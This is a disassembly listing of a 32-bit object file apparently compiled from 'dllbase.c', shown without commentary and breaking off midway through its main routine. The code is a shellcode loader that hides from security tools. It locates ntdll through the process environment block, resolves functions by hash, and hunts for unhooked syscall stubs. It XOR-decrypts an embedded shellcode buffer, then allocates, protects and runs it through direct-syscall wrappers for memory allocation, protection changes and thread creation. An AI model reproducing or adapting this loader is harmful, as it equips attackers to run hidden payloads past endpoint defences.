
24_dllbase_o_x86.bin:	file format coff-i386
architecture: i386
start address: 0x00000000
Characteristics 0x104
	line numbers stripped
	32 bit words

Time/Date               Thu Jan  1 08:00:00 1970

Sections:
Idx Name                        Size     VMA      Type
  0 .text                       00000000 00000000 TEXT
  1 .data                       00000000 00000000 DATA
  2 .bss                        00000000 00000000 BSS
  3 .text$task_memcpy           00000028 00000000 TEXT
  4 .text$task_memset           00000024 00000000 TEXT
  5 .text$findNtdllViaLdr       0000002c 00000000 TEXT
  6 .text$updateHash            0000001c 00000000 TEXT
  7 .text$finalizeHash          00000020 00000000 TEXT
  8 .text$returnCharHash        00000030 00000000 TEXT
  9 .text$findFunctionPtr_basic 00000064 00000000 TEXT
 10 .text$pivotSyscallJumps     00000064 00000000 TEXT
 11 .text$getSyscallAddr        00000024 00000000 TEXT
 12 .text.startup.main          0000041c 00000000 TEXT
 13 .text$DllMain               00000008 00000000 TEXT
 14 .rdata$zzz                  00000020 00000000 DATA
 15 .drectve                    00000010 00000000 DATA

SYMBOL TABLE:
[ 0](sec -2)(fl 0x00)(ty   0)(scl  67) (nx 1) 0x00000000 .file
AUX dllbase.c
[ 2](sec  4)(fl 0x00)(ty  20)(scl   2) (nx 1) 0x00000000 _task_memcpy
AUX Unknown
[ 4](sec  5)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _task_memset
[ 5](sec  6)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _findNtdllViaLdr
[ 6](sec  7)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _updateHash
[ 7](sec  8)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _finalizeHash
[ 8](sec  9)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _returnCharHash
[ 9](sec 10)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _findFunctionPtr_basic
[10](sec 11)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _pivotSyscallJumps
[11](sec 12)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _getSyscallAddr
[12](sec 13)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _main
[13](sec 14)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _DllMain@12
[14](sec  1)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[16](sec  2)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .data
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[18](sec  3)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .bss
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[20](sec  4)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memcpy
AUX scnlen 0x27 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[22](sec  5)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memset
AUX scnlen 0x22 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[24](sec  6)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findNtdllViaLdr
AUX scnlen 0x2b nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[26](sec  7)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$updateHash
AUX scnlen 0x1a nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[28](sec  8)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$finalizeHash
AUX scnlen 0x1d nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[30](sec  9)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$returnCharHash
AUX scnlen 0x2d nreloc 2 nlnno 0 checksum 0x0 assoc 0 comdat 0
[32](sec 10)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findFunctionPtr_basic
AUX scnlen 0x62 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 0
[34](sec 11)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$pivotSyscallJumps
AUX scnlen 0x63 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[36](sec 12)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$getSyscallAddr
AUX scnlen 0x23 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[38](sec 13)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text.startup.main
AUX scnlen 0x41c nreloc 36 nlnno 0 checksum 0x0 assoc 0 comdat 0
[40](sec 14)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$DllMain
AUX scnlen 0x8 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[42](sec 15)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$zzz
AUX scnlen 0x1e nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[44](sec 16)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .drectve
AUX scnlen 0xf nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[46](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 ___main
[47](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _SHELLCODE_SIZE
[48](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp__GetNativeSystemInfo@4
[49](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _SHELLCODE_BUFFER
[50](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 _KEY_BUFFER
[51](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtAllocateVirtualMemory
[52](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtProtectVirtualMemory
[53](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtCreateThreadEx
[54](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 _WarCallNtWaitForSingleObject

Disassembly of section .text$task_memcpy:

00000000 <_task_memcpy>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 57                           	pushl	%edi
       4: 8b 45 08                     	movl	0x8(%ebp), %eax
       7: 56                           	pushl	%esi
       8: 8b 75 0c                     	movl	0xc(%ebp), %esi
       b: 85 c0                        	testl	%eax, %eax
       d: 74 12                        	je	0x21 <_task_memcpy+0x21>
       f: 85 f6                        	testl	%esi, %esi
      11: 74 0e                        	je	0x21 <_task_memcpy+0x21>
      13: 8b 55 10                     	movl	0x10(%ebp), %edx
      16: 89 c7                        	movl	%eax, %edi
      18: 01 c2                        	addl	%eax, %edx
      1a: 39 fa                        	cmpl	%edi, %edx
      1c: 74 05                        	je	0x23 <_task_memcpy+0x23>
      1e: a4                           	movsb	(%esi), %es:(%edi)
      1f: eb f9                        	jmp	0x1a <_task_memcpy+0x1a>
      21: 31 c0                        	xorl	%eax, %eax
      23: 5e                           	popl	%esi
      24: 5f                           	popl	%edi
      25: 5d                           	popl	%ebp
      26: c3                           	retl
      27: 90                           	nop

Disassembly of section .text$task_memset:

00000000 <_task_memset>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 53                           	pushl	%ebx
       4: 8b 45 08                     	movl	0x8(%ebp), %eax
       7: 85 c0                        	testl	%eax, %eax
       9: 74 14                        	je	0x1f <_task_memset+0x1f>
       b: 8b 4d 10                     	movl	0x10(%ebp), %ecx
       e: 89 c2                        	movl	%eax, %edx
      10: 01 c1                        	addl	%eax, %ecx
      12: 39 ca                        	cmpl	%ecx, %edx
      14: 74 09                        	je	0x1f <_task_memset+0x1f>
      16: 8a 5d 0c                     	movb	0xc(%ebp), %bl
      19: 42                           	incl	%edx
      1a: 88 5a ff                     	movb	%bl, -0x1(%edx)
      1d: eb f3                        	jmp	0x12 <_task_memset+0x12>
      1f: 5b                           	popl	%ebx
      20: 5d                           	popl	%ebp
      21: c3                           	retl
      22: 90                           	nop
      23: 90                           	nop

Disassembly of section .text$findNtdllViaLdr:

00000000 <_findNtdllViaLdr>:
       0: 64 a1 30 00 00 00            	movl	%fs:0x30, %eax
       6: 8b 40 0c                     	movl	0xc(%eax), %eax
       9: 66 81 38 4d 5a               	cmpw	$0x5a4d, (%eax)         # imm = 0x5A4D
       e: 75 17                        	jne	0x27 <_findNtdllViaLdr+0x27>
      10: 8b 50 3c                     	movl	0x3c(%eax), %edx
      13: 8d 4a c0                     	leal	-0x40(%edx), %ecx
      16: 81 f9 bf 03 00 00            	cmpl	$0x3bf, %ecx            # imm = 0x3BF
      1c: 77 09                        	ja	0x27 <_findNtdllViaLdr+0x27>
      1e: 81 3c 10 50 45 00 00         	cmpl	$0x4550, (%eax,%edx)    # imm = 0x4550
      25: 74 03                        	je	0x2a <_findNtdllViaLdr+0x2a>
      27: 48                           	decl	%eax
      28: eb df                        	jmp	0x9 <_findNtdllViaLdr+0x9>
      2a: c3                           	retl
      2b: 90                           	nop

Disassembly of section .text$updateHash:

00000000 <_updateHash>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 0f be 45 0c                  	movsbl	0xc(%ebp), %eax
       7: 03 45 08                     	addl	0x8(%ebp), %eax
       a: 89 c2                        	movl	%eax, %edx
       c: c1 e8 08                     	shrl	$0x8, %eax
       f: 5d                           	popl	%ebp
      10: 01 d0                        	addl	%edx, %eax
      12: 89 c2                        	movl	%eax, %edx
      14: c1 e2 07                     	shll	$0x7, %edx
      17: 31 d0                        	xorl	%edx, %eax
      19: c3                           	retl
      1a: 90                           	nop
      1b: 90                           	nop

Disassembly of section .text$finalizeHash:

00000000 <_finalizeHash>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 8b 55 08                     	movl	0x8(%ebp), %edx
       6: 5d                           	popl	%ebp
       7: 89 d0                        	movl	%edx, %eax
       9: 83 f0 09                     	xorl	$0x9, %eax
       c: 01 c2                        	addl	%eax, %edx
       e: 89 d0                        	movl	%edx, %eax
      10: c1 e0 0d                     	shll	$0xd, %eax
      13: 31 d0                        	xorl	%edx, %eax
      15: 89 c2                        	movl	%eax, %edx
      17: c1 ea 13                     	shrl	$0x13, %edx
      1a: 01 d0                        	addl	%edx, %eax
      1c: c3                           	retl
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$returnCharHash:

00000000 <_returnCharHash>:
       0: 55                           	pushl	%ebp
       1: b8 10 00 00 00               	movl	$0x10, %eax
       6: 89 e5                        	movl	%esp, %ebp
       8: 83 ec 18                     	subl	$0x18, %esp
       b: 8b 4d 08                     	movl	0x8(%ebp), %ecx
       e: 0f be 11                     	movsbl	(%ecx), %edx
      11: 84 d2                        	testb	%dl, %dl
      13: 74 0f                        	je	0x24 <_returnCharHash+0x24>
      15: 89 54 24 04                  	movl	%edx, 0x4(%esp)
      19: 41                           	incl	%ecx
      1a: 89 04 24                     	movl	%eax, (%esp)
      1d: e8 00 00 00 00               	calll	0x22 <_returnCharHash+0x22>
			0000001e:  IMAGE_REL_I386_REL32	.text$updateHash
      22: eb ea                        	jmp	0xe <_returnCharHash+0xe>
      24: 89 45 08                     	movl	%eax, 0x8(%ebp)
      27: c9                           	leave
      28: e9 00 00 00 00               	jmp	0x2d <_returnCharHash+0x2d>
			00000029:  IMAGE_REL_I386_REL32	.text$finalizeHash
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$findFunctionPtr_basic:

00000000 <_findFunctionPtr_basic>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 57                           	pushl	%edi
       4: 56                           	pushl	%esi
       5: 53                           	pushl	%ebx
       6: 31 db                        	xorl	%ebx, %ebx
       8: 83 ec 2c                     	subl	$0x2c, %esp
       b: 8b 7d 0c                     	movl	0xc(%ebp), %edi
       e: 8b 47 3c                     	movl	0x3c(%edi), %eax
      11: 8b 74 07 78                  	movl	0x78(%edi,%eax), %esi
      15: 01 fe                        	addl	%edi, %esi
      17: 8b 46 20                     	movl	0x20(%esi), %eax
      1a: 01 f8                        	addl	%edi, %eax
      1c: 89 45 e4                     	movl	%eax, -0x1c(%ebp)
      1f: 8b 46 18                     	movl	0x18(%esi), %eax
      22: 89 45 e0                     	movl	%eax, -0x20(%ebp)
      25: 39 5d e0                     	cmpl	%ebx, -0x20(%ebp)
      28: 74 2e                        	je	0x58 <_findFunctionPtr_basic+0x58>
      2a: 8b 55 e4                     	movl	-0x1c(%ebp), %edx
      2d: 8b 04 9a                     	movl	(%edx,%ebx,4), %eax
      30: 01 f8                        	addl	%edi, %eax
      32: 89 04 24                     	movl	%eax, (%esp)
      35: e8 00 00 00 00               	calll	0x3a <_findFunctionPtr_basic+0x3a>
			00000036:  IMAGE_REL_I386_REL32	.text$returnCharHash
      3a: 3b 45 08                     	cmpl	0x8(%ebp), %eax
      3d: 75 16                        	jne	0x55 <_findFunctionPtr_basic+0x55>
      3f: 01 db                        	addl	%ebx, %ebx
      41: 01 fb                        	addl	%edi, %ebx
      43: 03 5e 24                     	addl	0x24(%esi), %ebx
      46: 0f b7 03                     	movzwl	(%ebx), %eax
      49: 8d 04 87                     	leal	(%edi,%eax,4), %eax
      4c: 03 46 1c                     	addl	0x1c(%esi), %eax
      4f: 03 38                        	addl	(%eax), %edi
      51: 89 f8                        	movl	%edi, %eax
      53: eb 05                        	jmp	0x5a <_findFunctionPtr_basic+0x5a>
      55: 43                           	incl	%ebx
      56: eb cd                        	jmp	0x25 <_findFunctionPtr_basic+0x25>
      58: 31 c0                        	xorl	%eax, %eax
      5a: 83 c4 2c                     	addl	$0x2c, %esp
      5d: 5b                           	popl	%ebx
      5e: 5e                           	popl	%esi
      5f: 5f                           	popl	%edi
      60: 5d                           	popl	%ebp
      61: c3                           	retl
      62: 90                           	nop
      63: 90                           	nop

Disassembly of section .text$pivotSyscallJumps:

00000000 <_pivotSyscallJumps>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 53                           	pushl	%ebx
       4: 8b 55 08                     	movl	0x8(%ebp), %edx
       7: 8b 4d 0c                     	movl	0xc(%ebp), %ecx
       a: 8b 45 10                     	movl	0x10(%ebp), %eax
       d: 80 7a ff cc                  	cmpb	$-0x34, -0x1(%edx)
      11: 74 4b                        	je	0x5e <_pivotSyscallJumps+0x5e>
      13: 85 c0                        	testl	%eax, %eax
      15: 75 03                        	jne	0x1a <_pivotSyscallJumps+0x1a>
      17: 83 ea 20                     	subl	$0x20, %edx
      1a: 80 7a 03 e9                  	cmpb	$-0x17, 0x3(%edx)
      1e: 8a 1a                        	movb	(%edx), %bl
      20: 74 05                        	je	0x27 <_pivotSyscallJumps+0x27>
      22: 80 fb e9                     	cmpb	$-0x17, %bl
      25: 75 05                        	jne	0x2c <_pivotSyscallJumps+0x2c>
      27: 41                           	incl	%ecx
      28: 31 c0                        	xorl	%eax, %eax
      2a: eb e1                        	jmp	0xd <_pivotSyscallJumps+0xd>
      2c: 31 c0                        	xorl	%eax, %eax
      2e: 80 fb b8                     	cmpb	$-0x48, %bl
      31: 75 2d                        	jne	0x60 <_pivotSyscallJumps+0x60>
      33: 80 7a 05 e8                  	cmpb	$-0x18, 0x5(%edx)
      37: 75 27                        	jne	0x60 <_pivotSyscallJumps+0x60>
      39: 80 7a 06 03                  	cmpb	$0x3, 0x6(%edx)
      3d: 75 21                        	jne	0x60 <_pivotSyscallJumps+0x60>
      3f: 80 7a 0d 8b                  	cmpb	$-0x75, 0xd(%edx)
      43: 75 1b                        	jne	0x60 <_pivotSyscallJumps+0x60>
      45: 80 7a 0e d4                  	cmpb	$-0x2c, 0xe(%edx)
      49: 75 15                        	jne	0x60 <_pivotSyscallJumps+0x60>
      4b: 0f b6 42 02                  	movzbl	0x2(%edx), %eax
      4f: c1 e0 08                     	shll	$0x8, %eax
      52: 89 c3                        	movl	%eax, %ebx
      54: 0f b6 42 01                  	movzbl	0x1(%edx), %eax
      58: 09 d8                        	orl	%ebx, %eax
      5a: 01 c8                        	addl	%ecx, %eax
      5c: eb 02                        	jmp	0x60 <_pivotSyscallJumps+0x60>
      5e: 31 c0                        	xorl	%eax, %eax
      60: 5b                           	popl	%ebx
      61: 5d                           	popl	%ebp
      62: c3                           	retl
      63: 90                           	nop

Disassembly of section .text$getSyscallAddr:

00000000 <_getSyscallAddr>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 8b 45 08                     	movl	0x8(%ebp), %eax
       6: 8d 50 14                     	leal	0x14(%eax), %edx
       9: 80 38 0f                     	cmpb	$0xf, (%eax)
       c: 75 0c                        	jne	0x1a <_getSyscallAddr+0x1a>
       e: 80 78 01 34                  	cmpb	$0x34, 0x1(%eax)
      12: 75 06                        	jne	0x1a <_getSyscallAddr+0x1a>
      14: 80 78 02 c3                  	cmpb	$-0x3d, 0x2(%eax)
      18: 74 07                        	je	0x21 <_getSyscallAddr+0x21>
      1a: 40                           	incl	%eax
      1b: 39 c2                        	cmpl	%eax, %edx
      1d: 75 ea                        	jne	0x9 <_getSyscallAddr+0x9>
      1f: 31 c0                        	xorl	%eax, %eax
      21: 5d                           	popl	%ebp
      22: c3                           	retl
      23: 90                           	nop

Disassembly of section .text.startup.main:

00000000 <_main>:
       0: 8d 4c 24 04                  	leal	0x4(%esp), %ecx
       4: 83 e4 f0                     	andl	$-0x10, %esp
       7: ff 71 fc                     	pushl	-0x4(%ecx)
       a: 55                           	pushl	%ebp
       b: 89 e5                        	movl	%esp, %ebp
       d: 57                           	pushl	%edi
       e: 56                           	pushl	%esi
       f: 53                           	pushl	%ebx
      10: 51                           	pushl	%ecx
      11: 81 ec a8 00 00 00            	subl	$0xa8, %esp
      17: e8 00 00 00 00               	calll	0x1c <_main+0x1c>
			00000018:  IMAGE_REL_I386_REL32	___main
      1c: e8 00 00 00 00               	calll	0x21 <_main+0x21>
			0000001d:  IMAGE_REL_I386_REL32	.text$findNtdllViaLdr
      21: 85 c0                        	testl	%eax, %eax
      23: 0f 84 e7 03 00 00            	je	0x410 <_main+0x410>
      29: 89 c6                        	movl	%eax, %esi
      2b: a1 00 00 00 00               	movl	0x0, %eax
			0000002c:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
      30: c7 04 24 10 39 1f ce         	movl	$0xce1f3910, (%esp)     # imm = 0xCE1F3910
      37: 8d 7d c4                     	leal	-0x3c(%ebp), %edi
      3a: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      3e: c7 45 b8 00 00 00 00         	movl	$0x0, -0x48(%ebp)
      45: 89 45 bc                     	movl	%eax, -0x44(%ebp)
      48: c7 45 c0 00 00 00 00         	movl	$0x0, -0x40(%ebp)
      4f: e8 00 00 00 00               	calll	0x54 <_main+0x54>
			00000050:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      54: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      58: c7 04 24 11 15 41 df         	movl	$0xdf411511, (%esp)     # imm = 0xDF411511
      5f: 89 45 a4                     	movl	%eax, -0x5c(%ebp)
      62: e8 00 00 00 00               	calll	0x67 <_main+0x67>
			00000063:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      67: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      6b: c7 04 24 15 03 47 6a         	movl	$0x6a470315, (%esp)     # imm = 0x6A470315
      72: 89 c3                        	movl	%eax, %ebx
      74: e8 00 00 00 00               	calll	0x79 <_main+0x79>
			00000075:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      79: 89 74 24 04                  	movl	%esi, 0x4(%esp)
      7d: c7 04 24 58 3f 1c d9         	movl	$0xd91c3f58, (%esp)     # imm = 0xD91C3F58
      84: 89 45 a0                     	movl	%eax, -0x60(%ebp)
      87: e8 00 00 00 00               	calll	0x8c <_main+0x8c>
			00000088:  IMAGE_REL_I386_REL32	.text$findFunctionPtr_basic
      8c: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      94: 89 45 9c                     	movl	%eax, -0x64(%ebp)
      97: 8b 45 a4                     	movl	-0x5c(%ebp), %eax
      9a: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      a2: 89 04 24                     	movl	%eax, (%esp)
      a5: e8 00 00 00 00               	calll	0xaa <_main+0xaa>
			000000a6:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      aa: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      b2: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      ba: 89 1c 24                     	movl	%ebx, (%esp)
      bd: 66 89 45 9a                  	movw	%ax, -0x66(%ebp)
      c1: e8 00 00 00 00               	calll	0xc6 <_main+0xc6>
			000000c2:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      c6: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      ce: 66 89 45 98                  	movw	%ax, -0x68(%ebp)
      d2: 8b 45 a0                     	movl	-0x60(%ebp), %eax
      d5: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      dd: 89 04 24                     	movl	%eax, (%esp)
      e0: e8 00 00 00 00               	calll	0xe5 <_main+0xe5>
			000000e1:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
      e5: c7 44 24 08 01 00 00 00      	movl	$0x1, 0x8(%esp)
      ed: 66 89 45 96                  	movw	%ax, -0x6a(%ebp)
      f1: 8b 45 9c                     	movl	-0x64(%ebp), %eax
      f4: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      fc: 89 04 24                     	movl	%eax, (%esp)
      ff: e8 00 00 00 00               	calll	0x104 <_main+0x104>
			00000100:  IMAGE_REL_I386_REL32	.text$pivotSyscallJumps
     104: 66 89 45 94                  	movw	%ax, -0x6c(%ebp)
     108: 8b 45 a4                     	movl	-0x5c(%ebp), %eax
     10b: 89 04 24                     	movl	%eax, (%esp)
     10e: e8 00 00 00 00               	calll	0x113 <_main+0x113>
			0000010f:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     113: 89 1c 24                     	movl	%ebx, (%esp)
     116: 89 45 90                     	movl	%eax, -0x70(%ebp)
     119: e8 00 00 00 00               	calll	0x11e <_main+0x11e>
			0000011a:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     11e: 89 45 88                     	movl	%eax, -0x78(%ebp)
     121: 8b 45 a0                     	movl	-0x60(%ebp), %eax
     124: 89 04 24                     	movl	%eax, (%esp)
     127: e8 00 00 00 00               	calll	0x12c <_main+0x12c>
			00000128:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     12c: 89 45 8c                     	movl	%eax, -0x74(%ebp)
     12f: 8b 45 9c                     	movl	-0x64(%ebp), %eax
     132: 89 04 24                     	movl	%eax, (%esp)
     135: e8 00 00 00 00               	calll	0x13a <_main+0x13a>
			00000136:  IMAGE_REL_I386_REL32	.text$getSyscallAddr
     13a: b9 09 00 00 00               	movl	$0x9, %ecx
     13f: 89 c6                        	movl	%eax, %esi
     141: 31 c0                        	xorl	%eax, %eax
     143: f3 ab                        	rep		stosl	%eax, %es:(%edi)
     145: 8d 45 c4                     	leal	-0x3c(%ebp), %eax
     148: 89 04 24                     	movl	%eax, (%esp)
     14b: ff 15 00 00 00 00            	calll	*0x0
			0000014d:  IMAGE_REL_I386_DIR32	__imp__GetNativeSystemInfo@4
     151: 66 83 7d c4 09               	cmpw	$0x9, -0x3c(%ebp)
     156: 8b 55 88                     	movl	-0x78(%ebp), %edx
     159: 50                           	pushl	%eax
     15a: 0f 85 41 01 00 00            	jne	0x2a1 <_main+0x2a1>
     160: 8d 7d bc                     	leal	-0x44(%ebp), %edi
     163: 8d 75 b8                     	leal	-0x48(%ebp), %esi
     166: c7 44 24 14 04 00 00 00      	movl	$0x4, 0x14(%esp)
     16e: c7 44 24 10 00 30 00 00      	movl	$0x3000, 0x10(%esp)     # imm = 0x3000
     176: 89 7c 24 0c                  	movl	%edi, 0xc(%esp)
     17a: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     182: 89 74 24 04                  	movl	%esi, 0x4(%esp)
     186: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     18d: ff d3                        	calll	*%ebx
     18f: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     192: 83 ec 18                     	subl	$0x18, %esp
     195: 85 c0                        	testl	%eax, %eax
     197: 0f 84 73 02 00 00            	je	0x410 <_main+0x410>
     19d: 8b 15 00 00 00 00            	movl	0x0, %edx
			0000019f:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     1a3: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			000001a7:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     1ab: 89 04 24                     	movl	%eax, (%esp)
     1ae: 89 54 24 08                  	movl	%edx, 0x8(%esp)
     1b2: e8 00 00 00 00               	calll	0x1b7 <_main+0x1b7>
			000001b3:  IMAGE_REL_I386_REL32	.text$task_memcpy
     1b7: a1 00 00 00 00               	movl	0x0, %eax
			000001b8:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     1bc: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     1c4: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
			000001c7:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     1cb: 89 44 24 08                  	movl	%eax, 0x8(%esp)
     1cf: e8 00 00 00 00               	calll	0x1d4 <_main+0x1d4>
			000001d0:  IMAGE_REL_I386_REL32	.text$task_memset
     1d4: 31 c0                        	xorl	%eax, %eax
     1d6: 31 d2                        	xorl	%edx, %edx
     1d8: 39 15 00 00 00 00            	cmpl	%edx, 0x0
			000001da:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     1de: 7e 1a                        	jle	0x1fa <_main+0x1fa>
     1e0: 8b 4d b8                     	movl	-0x48(%ebp), %ecx
     1e3: 8a 98 00 00 00 00            	movb	(%eax), %bl
			000001e5:  IMAGE_REL_I386_DIR32	_KEY_BUFFER
     1e9: 01 d1                        	addl	%edx, %ecx
     1eb: 30 19                        	xorb	%bl, (%ecx)
     1ed: 83 f8 07                     	cmpl	$0x7, %eax
     1f0: 74 03                        	je	0x1f5 <_main+0x1f5>
     1f2: 40                           	incl	%eax
     1f3: eb 02                        	jmp	0x1f7 <_main+0x1f7>
     1f5: 31 c0                        	xorl	%eax, %eax
     1f7: 42                           	incl	%edx
     1f8: eb de                        	jmp	0x1d8 <_main+0x1d8>
     1fa: 8d 45 b4                     	leal	-0x4c(%ebp), %eax
     1fd: c7 44 24 0c 20 00 00 00      	movl	$0x20, 0xc(%esp)
     205: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     209: 8b 45 a4                     	movl	-0x5c(%ebp), %eax
     20c: 89 7c 24 08                  	movl	%edi, 0x8(%esp)
     210: 89 74 24 04                  	movl	%esi, 0x4(%esp)
     214: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     21b: ff d0                        	calll	*%eax
     21d: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     220: 83 ec 14                     	subl	$0x14, %esp
     223: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     227: 8d 45 c0                     	leal	-0x40(%ebp), %eax
     22a: 89 04 24                     	movl	%eax, (%esp)
     22d: 8b 45 9c                     	movl	-0x64(%ebp), %eax
     230: c7 44 24 28 00 00 00 00      	movl	$0x0, 0x28(%esp)
     238: c7 44 24 24 00 00 02 00      	movl	$0x20000, 0x24(%esp)    # imm = 0x20000
     240: c7 44 24 20 00 00 02 00      	movl	$0x20000, 0x20(%esp)    # imm = 0x20000
     248: c7 44 24 1c 00 00 00 00      	movl	$0x0, 0x1c(%esp)
     250: c7 44 24 18 00 00 00 00      	movl	$0x0, 0x18(%esp)
     258: c7 44 24 14 00 00 00 00      	movl	$0x0, 0x14(%esp)
     260: c7 44 24 0c ff ff ff ff      	movl	$0xffffffff, 0xc(%esp)  # imm = 0xFFFFFFFF
     268: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     270: c7 44 24 04 ff 03 1f 00      	movl	$0x1f03ff, 0x4(%esp)    # imm = 0x1F03FF
     278: ff d0                        	calll	*%eax
     27a: 8b 45 a0                     	movl	-0x60(%ebp), %eax
     27d: 83 ec 2c                     	subl	$0x2c, %esp
     280: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     288: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     290: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     297: ff d0                        	calll	*%eax
     299: 83 ec 0c                     	subl	$0xc, %esp
     29c: e9 6f 01 00 00               	jmp	0x410 <_main+0x410>
     2a1: 0f b7 45 98                  	movzwl	-0x68(%ebp), %eax
     2a5: 89 54 24 1c                  	movl	%edx, 0x1c(%esp)
     2a9: c7 44 24 14 04 00 00 00      	movl	$0x4, 0x14(%esp)
     2b1: 89 44 24 18                  	movl	%eax, 0x18(%esp)
     2b5: 8d 45 bc                     	leal	-0x44(%ebp), %eax
     2b8: 89 44 24 0c                  	movl	%eax, 0xc(%esp)
